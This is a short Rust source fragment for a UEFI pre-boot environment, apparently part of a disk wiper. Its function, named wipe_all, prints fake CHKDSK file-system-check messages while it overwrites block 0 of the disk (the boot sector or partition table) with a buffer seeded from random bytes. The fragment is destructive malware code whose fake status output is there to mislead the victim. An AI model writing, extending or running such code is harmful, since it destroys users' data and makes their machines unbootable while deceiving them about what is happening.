#![no_std]
#![no_main]
use core::arch::x86_64::_rdrand64_step;
use uefi::proto::media::block::BlockIO;

fn wipe_all(bio: &mut BlockIO) {
    println!("Checking file system on C:");
    println!("The type of the file system is NTFS.");
    println!("CHKDSK is verifying files (stage 1 of 3)...");
    let mut buf = [0u8; 4096];
    let mut val = 0u64;
    unsafe { _rdrand64_step(&mut val); }
    buf[0..8].copy_from_slice(&val.to_le_bytes());
    let _ = bio.write_blocks(bio.media().media_id(), 0, &buf);
}
